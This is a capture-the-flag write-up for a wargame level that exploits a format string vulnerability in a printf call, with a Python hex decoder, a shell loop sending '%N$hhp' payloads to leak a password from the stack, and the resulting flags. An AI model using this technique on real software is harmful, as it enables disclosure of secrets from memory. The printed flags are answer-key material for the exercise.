## Access for level02
```
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```

## Explanation
At the end of the program, there is an unprotected `printf` call that uses the username input directly as its `format string`. This means we can exploit the format string vulnerability to read or modify stack memory.

The program also reads the `password` for the next level and stores it on the stack.

By using printf with the `%p` specifier, we can scan the stack to locate the password, which is stored in `little-endian format`.

Finally, we just need to convert the extracted bytes into a readable string.


## Exploitation

> Python script to read hex values and convert them to ASCII
```py
#!/usr/bin/env python2
# main.py
import re
import binascii

def extract_and_decode_hex(s):
    matches = re.findall(r'0x[0-9A-Fa-f]+', s)
    result = []

    for m in matches:
        hex_str = m[2:]  # remove '0x'
        # Make sure even number of digits
        if len(hex_str) % 2 != 0:
            hex_str = '0' + hex_str
        try:
            data = binascii.unhexlify(hex_str)
            decoded = ''.join(
                (c if 32 <= ord(c) <= 126 else '?') for c in data
            )
            result.append(decoded)
        except (TypeError, binascii.Error):
            continue

    return ''.join(result)

user_input = raw_input().strip()
output = extract_and_decode_hex(user_input)
print(output)
```


> Shell script to scan the stack
```
for i in {1..200}; do
  python -c "print '%$i\$hhp' + '\n'*200" | ~/level02 | tail -n 1 | python /tmp/main.py | rev
done
```

> Results

```
?????

Hh74RPnu
Q9sa5JAE
XgNWCqz7
sXGnh5J5
M9KfPg3H

%28$hhp

```

> Concatenate the password

```
Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
```

## Flag for level03
```
Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
```
